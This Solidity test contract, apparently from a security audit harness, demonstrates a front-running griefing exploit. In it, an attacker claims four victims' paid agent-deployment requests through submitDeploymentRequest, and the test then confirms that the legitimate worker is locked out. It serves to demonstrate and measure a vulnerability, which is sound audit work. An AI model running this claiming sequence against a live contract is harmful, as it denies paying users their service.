// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L07_r1 is ExhibitHarness {
    uint256 private constant FEE = 1e18;
    bytes32[] private attackProjectIds;
    bytes32[] private attackRequestIds;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _createVictimRequest(address victim, bytes32 pid) private returns (bytes32 reqId) {
        mockToken.mint(victim, FEE);
        vm.prank(victim);
        mockToken.approve(address(blueprint), FEE);
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }

    function _prepareAttackRequests() private {
        for (uint256 i = 0; i < 4; i++) {
            address v = address(uint160(0x2000 + i));
            _victim(v);
            bytes32 pid = bytes32(uint256(100 + i));
            bytes32 req = _createVictimRequest(v, pid);
            attackProjectIds.push(pid);
            attackRequestIds.push(req);
        }
    }

    function _assertClaimed(bytes32 reqId, address attacker) private view {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqId)
        );
        require(ok, "staticcall failed");
        (uint8 status, address worker) = abi.decode(data, (uint8, address));
        assertEq(uint256(status), 2);
        assertEq(worker, attacker);
    }

    function exploit() internal override {
        address attacker = address(0xA77AC);
        address legitWorker = address(0xB0B);
        address victimBefore = address(0x1001);

        _victim(victimBefore);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 pidBefore = bytes32(uint256(1));
        bytes32 reqBefore = _createVictimRequest(victimBefore, pidBefore);

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        assertTrue(okBefore, "legit worker could not pick up before attack");

        _prepareAttackRequests();

        vm.startPrank(attacker);
        uint256 gasStart = gasleft();
        for (uint256 i = 0; i < attackRequestIds.length; i++) {
            blueprint.submitDeploymentRequest(attackProjectIds[i], attackRequestIds[i]);
        }
        uint256 gasUsed = gasStart - gasleft();
        vm.stopPrank();

        for (uint256 i = 0; i < attackRequestIds.length; i++) {
            _assertClaimed(attackRequestIds[i], attacker);
        }

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature(
                "submitDeploymentRequest(bytes32,bytes32)", attackProjectIds[0], attackRequestIds[0]
            )
        );
        assertFalse(okAfter, "operation still works");

        _impact("griefed_requests", attackRequestIds.length);
        _impact("gas_per_griefed_request", gasUsed / attackRequestIds.length);
    }
}
